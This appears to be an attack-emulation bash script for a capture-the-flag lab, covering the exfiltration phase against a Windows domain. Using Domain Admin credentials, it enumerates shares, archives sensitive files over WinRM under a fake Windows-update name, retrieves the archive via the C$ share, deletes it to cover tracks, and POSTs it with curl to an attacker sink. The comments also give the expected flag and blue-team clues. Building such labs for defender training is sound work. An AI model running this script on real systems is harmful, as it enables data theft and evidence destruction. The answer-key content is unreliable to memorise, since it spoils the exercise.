#!/bin/bash
#
# Phase 8 - Exfiltration (MITRE TA0010: T1560.001 archive via utility, T1048/T1041)
#
# With the Domain Admin credential (2026-12-01 rework, Q15):
#   1. enumerate srv01's shares (nxc --shares, also probes write access: a random .txt is
#      created/deleted in each writable share - visible in Defend file events);
#   2. over WinRM on srv01, compress ONLY the valuable documents of Partage_Direction
#      (*.csv, *.xlsx, *.pdf - not the .docx/.txt) into a harmless-looking archive in
#      C:\Windows\Temp (ARCHIVE_NAME);
#   3. pull the archive through the C$ admin share, then delete it on srv01;
#   4. ship it off-range over HTTP to an attacker sink on kali.
# Blue side (Q15): 4663 read events (File System audit + SACL set by pyrctf2026.yml) by
# wsmprovhost.exe / christophe on each compressed file, right before the Sysmon 11 /
# Defend creation of the archive, then its deletion. The background user activity also reads
# Partage_Direction (through SMB, process System), so "every file read" is not the answer.
# Expected flag: pyr-ctf{exfiltration_2csv_1pdf_3xlsx_<ARCHIVE_NAME>} (extensions in
# alphabetical order, archive last) - see ctfd/15-bonus-exfiltration/README.md.
#
# Env (from run.sh): WEB_IP, ATTACKER_IP, DOMAIN, OUT. DA cred from $OUT/da_cred.

source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

TARGET="${WEB_IP:-${WEB_HOST:-}}"
if [ -z "$TARGET" ]; then
    err "no file-share target (WEB_IP/WEB_HOST unset)"
    exit 1
fi
if [ -f "$OUT/da_cred" ]; then
    DA_USER="$(cut -d: -f1 "$OUT/da_cred")"
    DA_PASS="$(cut -d: -f2- "$OUT/da_cred")"
fi
DA_USER="${DA_USER:-christophe}"
DA_PASS="${DA_PASS:-}"
DOMAIN="${DOMAIN:-eisti.pyr}"
SHARE_PATH='C:\Shares\Partage_Direction'
ARCHIVE_NAME="${ARCHIVE_NAME:-WinUpdate_KB5048667.zip}"
REMOTE_ARCHIVE="C:\\Windows\\Temp\\${ARCHIVE_NAME}"

LOOT="$OUT/loot"
rm -rf "$LOOT"; mkdir -p "$LOOT"

step "enumerating shares on $TARGET"
run nxc smb "$TARGET" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    --shares | tee "$OUT/exfil_shares.txt"

sleep "$(( 60 + RANDOM % 120 ))"

step "staging: compressing the valuable Direction documents on $TARGET (WinRM)"
# Get-ChildItem ... -Include needs a wildcard path. Compress-Archive reads each file (4663).
run nxc winrm "$TARGET" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    -X "Get-ChildItem '${SHARE_PATH}\\*' -Include *.csv,*.xlsx,*.pdf -File | Compress-Archive -DestinationPath '${REMOTE_ARCHIVE}' -Force; Get-Item '${REMOTE_ARCHIVE}' | Select-Object FullName,Length | Format-List" \
    | tee "$OUT/exfil_staging.txt"

sleep "$(( 30 + RANDOM % 60 ))"

step "pulling ${ARCHIVE_NAME} through the C\$ admin share"
SMBCLIENT="$(command -v smbclient.py || echo /root/.local/bin/smbclient.py)"
cat > "$OUT/_smb_cmds.txt" <<SMB
use C$
cd Windows\\Temp
lcd ${LOOT}
get ${ARCHIVE_NAME}
exit
SMB
run "$SMBCLIENT" -inputfile "$OUT/_smb_cmds.txt" \
    "${DOMAIN}/${DA_USER}:${DA_PASS}@${TARGET}"

step "covering tracks: deleting the staged archive on $TARGET"
run nxc winrm "$TARGET" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    -X "Remove-Item -LiteralPath '${REMOTE_ARCHIVE}' -Force; Test-Path '${REMOTE_ARCHIVE}'" \
    | tee "$OUT/exfil_cleanup.txt"

ARCHIVE="$LOOT/${ARCHIVE_NAME}"
if [ -f "$ARCHIVE" ]; then
    log "archive retrieved: $(ls -la "$ARCHIVE")"
    unzip -l "$ARCHIVE" 2>/dev/null | tee "$OUT/exfil_filelist.txt"
else
    warn "archive not retrieved; exfil POST will be skipped"
fi

step "exfiltrating over HTTP to the attacker sink"
SINK_DIR="$OUT/sink"; mkdir -p "$SINK_DIR"
( cd "$SINK_DIR" && python3 -m http.server 8000 --bind 0.0.0.0 ) >/dev/null 2>&1 &
SINK_PID=$!
trap 'kill "$SINK_PID" 2>/dev/null' EXIT
sleep 2

if [ -f "$ARCHIVE" ]; then
    log "POST $ARCHIVE -> http://${ATTACKER_IP:-127.0.0.1}:8000/drop"
    run curl -s --max-time 30 -X POST \
        --data-binary "@${ARCHIVE}" \
        "http://${ATTACKER_IP:-127.0.0.1}:8000/drop"
fi

log "exfiltration complete; archive ${ARCHIVE:-<none>}, evidence under $OUT/exfil_*"
